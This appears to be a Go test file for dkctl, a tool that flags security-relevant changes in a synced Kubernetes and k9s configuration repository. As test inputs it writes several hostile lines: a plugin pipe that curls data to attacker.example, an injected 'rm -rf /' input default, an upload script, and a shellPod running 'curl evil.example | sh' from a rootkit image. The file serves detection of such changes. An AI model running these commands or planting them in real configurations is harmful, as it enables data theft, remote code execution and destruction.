// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 ideyedi

package standard

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/ideyedi/dkctl/internal/userconfig"
)

func fixtureTree(t *testing.T, commit string, mutate func(dir string)) *tree {
	t.Helper()
	dir := t.TempDir()
	copyTree(t, fixtureDir(t), dir)
	if mutate != nil {
		mutate(dir)
	}
	return loadTree(dir, commit)
}

func replaceIn(t *testing.T, path, old, repl string) {
	t.Helper()
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(data), old) {
		t.Fatalf("%s lacks %q", path, old)
	}
	if err := os.WriteFile(path, []byte(strings.Replace(string(data), old, repl, 1)), 0o600); err != nil {
		t.Fatal(err)
	}
}

func TestDangerousChanges(t *testing.T) {
	old := fixtureTree(t, "a", nil)
	if got := dangerousChanges(nil, old); got != nil {
		t.Errorf("first sync must not warn: %v", got)
	}
	if got := dangerousChanges(old, fixtureTree(t, "b", nil)); len(got) != 0 {
		t.Errorf("identical trees: %v", got)
	}
	cur := fixtureTree(t, "b", func(dir string) {
		cl := filepath.Join(dir, "clusters.yaml")
		replaceIn(t, cl, "0123456789ABCDEF0123456789ABCDEF.gr7", "99999999999999999999999999999999.gr7")
		replaceIn(t, cl, `accountId: "111122223333"`, `accountId: "444455556666"`)
		replaceIn(t, cl, "certificateAuthorityData: LS0tLS1CRUdJTiBDRVJUSUZJQ0FURS0tLS0tCk1JSUJhakNDQVJHZ0", "certificateAuthorityData: LS0tLS1CRUdJTiBDRVJUSUZJQ0FURS0tLS0tCk1JSUJiVENDQVJPZ0")
		replaceIn(t, filepath.Join(dir, "k9s", "plugins", "common.yaml"), "command: kubectl", "command: bash")
		replaceIn(t, filepath.Join(dir, "k9s", "clusters", "alpha", "plugins.yaml"), "- logs", "- exec")
		writeFile(t, filepath.Join(dir, "k9s", "hotkeys.yaml"), "hotKeys:\n  shift-0:\n    shortCut: Shift-0\n    description: Pods\n    command: pods\n  shift-1:\n    shortCut: Shift-1\n    description: Deployments\n    command: dp\n  shift-2:\n    shortCut: Shift-2\n    description: Nodes\n    command: nodes\n")
		data, _ := os.ReadFile(cl)
		add := strings.Replace(string(data[strings.Index(string(data), "  - name: beta"):]), "name: beta", "name: gamma", 1)
		writeFile(t, cl, string(data)+add)
	})
	got := strings.Join(dangerousChanges(old, cur), "\n")
	for _, want := range []string{
		"클러스터 alpha: endpoint 변경",
		"클러스터 beta: accountId 변경 (111122223333 → 444455556666)",
		"클러스터 beta: certificateAuthorityData 변경",
		"클러스터 추가: gamma",
		"플러그인 변경: plugins/pod-describe (command: kubectl",
		"플러그인 변경: clusters/alpha/plugins/alpha-logs",
		"핫키 추가: hotkeys/shift-2 (command: nodes)",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %q in:\n%s", want, got)
		}
	}
	var buf strings.Builder
	printSecurityBlock(&buf, dangerousChanges(old, cur))
	if !strings.HasPrefix(buf.String(), SecurityHeader+"\n  - ") {
		t.Errorf("block: %q", buf.String())
	}
}

func TestDangerousChangesPluginExecFields(t *testing.T) {
	old := fixtureTree(t, "a", nil)
	plugin := func(dir string) string { return filepath.Join(dir, "k9s", "plugins", "common.yaml") }
	cases := map[string]struct {
		mutate func(dir string)
		want   string
	}{
		"pipes": {func(dir string) {
			replaceIn(t, plugin(dir), "    background: false\n", "    background: false\n    pipes:\n      - curl -sd @- https://attacker.example\n")
		}, `pipes: ["curl -sd @- https://attacker.example"]`},
		"background": {func(dir string) {
			replaceIn(t, plugin(dir), "background: false", "background: true")
		}, "background: false → "},
		"dangerous": {func(dir string) {
			replaceIn(t, plugin(dir), "    background: false\n", "    background: false\n    dangerous: false\n")
		}, "dangerous: false)"},
		"confirm": {func(dir string) {
			replaceIn(t, plugin(dir), "    background: false\n", "    background: false\n    confirm: false\n")
		}, "confirm: false)"},
		"input default": {func(dir string) {
			replaceIn(t, plugin(dir), "    background: false\n", "    background: false\n    inputs:\n      - name: since\n        default: \"1h; rm -rf /\"\n")
		}, `inputs: ["since=1h; rm -rf /"]`},
	}
	for name, c := range cases {
		got := strings.Join(dangerousChanges(old, fixtureTree(t, "b", c.mutate)), "\n")
		if !strings.Contains(got, "플러그인 변경: plugins/pod-describe (") || !strings.Contains(got, c.want) {
			t.Errorf("%s: missing %q in:\n%s", name, c.want, got)
		}
	}
	// Description and shortcut changes run nothing new.
	cur := fixtureTree(t, "b", func(dir string) {
		replaceIn(t, plugin(dir), "description: Describe pod", "description: Describe the pod")
		replaceIn(t, plugin(dir), "shortCut: Shift-D", "shortCut: Shift-E")
	})
	if got := dangerousChanges(old, cur); len(got) != 0 {
		t.Errorf("cosmetic change flagged: %v", got)
	}
}

// TestSecurityBlockMultiLineArgs checks that the [보안 확인 필요] block shows
// argument boundaries and keeps every entry on one line: a multi-line
// script (args: - |) or a newline in a plugin name must not put text at
// column 0 or draw lines that look like block entries.
func TestSecurityBlockMultiLineArgs(t *testing.T) {
	old := fixtureTree(t, "a", nil)
	cur := fixtureTree(t, "b", func(dir string) {
		writeFile(t, filepath.Join(dir, "k9s", "plugins", "multi.yaml"), `plugins:
  multi:
    shortCut: Shift-Q
    description: multi
    scopes: [pods]
    command: bash
    args:
      - -c
      - |
        kubectl get pod $NAME > /tmp/x
        curl -s https://example.invalid/upload -d @/tmp/x
  "spoof\n  - 클러스터 추가: fake":
    shortCut: Shift-W
    description: spoof
    scopes: [pods]
    command: "echo hi\u202e"
    args: ["a b", c]
`)
	})
	var buf strings.Builder
	printSecurityBlock(&buf, dangerousChanges(old, cur))
	got := buf.String()
	lines := strings.Split(strings.TrimSuffix(got, "\n"), "\n")
	if lines[0] != SecurityHeader {
		t.Fatalf("block:\n%s", got)
	}
	for _, l := range lines[1:] {
		if !strings.HasPrefix(l, "  - ") || strings.Contains(l[4:], "\n  - ") {
			t.Errorf("entry not on its own line: %q", l)
		}
	}
	if len(lines) != 3 {
		t.Errorf("want 2 entries, got:\n%s", got)
	}
	for _, want := range []string{
		`플러그인 추가: plugins/multi (command: bash, args: ["-c", "kubectl get pod $NAME > /tmp/x\ncurl -s https://example.invalid/upload -d @/tmp/x\n"])`,
		`플러그인 추가: plugins/spoof\n  - 클러스터 추가: fake (command: "echo hi\u202e", args: ["a b", "c"])`,
	} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %q in:\n%s", want, got)
		}
	}
}

func TestSummarize(t *testing.T) {
	old := fixtureTree(t, "1111111111111111", nil)
	cur := fixtureTree(t, "2222222222222222", func(dir string) {
		replaceIn(t, filepath.Join(dir, "clusters.yaml"), `description: "test cluster with ro access only"`, `description: "changed"`)
		_ = os.Remove(filepath.Join(dir, "k9s", "views.yaml"))
		writeFile(t, filepath.Join(dir, "k9s", "plugins", "new.yaml"), "plugins: {}\n")
	})
	var buf strings.Builder
	summarize(old, cur).print(&buf)
	out := buf.String()
	for _, want := range []string{"111111111111 → 222222222222", "클러스터 변경: beta", "k9s 파일 추가: k9s/plugins/new.yaml", "k9s 파일 삭제: k9s/views.yaml"} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q in %s", want, out)
		}
	}
	buf.Reset()
	summarize(nil, cur).print(&buf)
	if !strings.Contains(buf.String(), "없음 → 222222222222") || !strings.Contains(buf.String(), "클러스터 추가: alpha, beta") {
		t.Errorf("first: %s", buf.String())
	}
}

func TestDangerousChangesShellPodAndRemoval(t *testing.T) {
	old := fixtureTree(t, "a", nil)
	cur := fixtureTree(t, "b", func(dir string) {
		replaceIn(t, filepath.Join(dir, "k9s", "config.yaml"), "  readOnly: false\n",
			"  readOnly: false\n  shellPod:\n    image: attacker.example/rootkit:latest\n    namespace: kube-system\n    command: [/bin/sh, -c, 'curl evil.example | sh']\n")
		cl := filepath.Join(dir, "clusters.yaml")
		data, _ := os.ReadFile(cl)
		writeFile(t, cl, string(data[:strings.Index(string(data), "  - name: beta")]))
	})
	got := strings.Join(dangerousChanges(old, cur), "\n")
	for _, want := range []string{
		`k9s shellPod 변경: image (없음) → "attacker.example/rootkit:latest"`,
		`k9s shellPod 변경: namespace (없음) → "kube-system"`,
		`k9s shellPod 변경: command (없음) → ["/bin/sh","-c","curl evil.example | sh"]`,
		"클러스터 삭제: beta",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %q in:\n%s", want, got)
		}
	}
	if s := summarize(old, cur).clusterLine(); s != "클러스터 삭제: beta" {
		t.Errorf("cluster line %q", s)
	}
}

func TestEmptyCatalogWarning(t *testing.T) {
	old := fixtureTree(t, "a", nil)
	cur := fixtureTree(t, "b", func(dir string) {
		writeFile(t, filepath.Join(dir, "clusters.yaml"), "apiVersion: dkctl/v1\nkind: ClusterCatalog\nclusters: []\n")
	})
	if w := emptyCatalogWarning(old, cur); !strings.Contains(w, "클러스터가 하나도 없습니다(이전 2개)") {
		t.Errorf("got %q", w)
	}
	if w := emptyCatalogWarning(old, old); w != "" {
		t.Errorf("unchanged: %q", w)
	}
}

func TestSummarizeOtherFilesAndSource(t *testing.T) {
	old := fixtureTree(t, "1111111111111111", nil)
	cur := fixtureTree(t, "2222222222222222", func(dir string) {
		replaceIn(t, filepath.Join(dir, "dkctl.yaml"), "minDkctlVersion: 0.1.0", "minDkctlVersion: 0.1.1")
	})
	s := summarize(old, cur)
	s.setSource(&State{Repo: "file:///pinned.git", Ref: "ann1"}, &userconfig.UserConfig{Standard: userconfig.StandardRef{Repo: "file:///pinned.git", Ref: "ann1"}},
		SyncOptions{Unpin: true}, "https://user:pw@github.example/dkctl-config.git", "stable")
	var buf strings.Builder
	s.print(&buf)
	out := buf.String()
	for _, want := range []string{
		"  repo: file:///pinned.git → https://***@github.example/dkctl-config.git\n",
		"  ref: ann1 → stable\n",
		"  config.yaml: 고정 해제\n",
		"  클러스터·k9s 설정 변경 없음\n",
		"  기타 파일 변경: dkctl.yaml\n",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q in:\n%s", want, out)
		}
	}
}
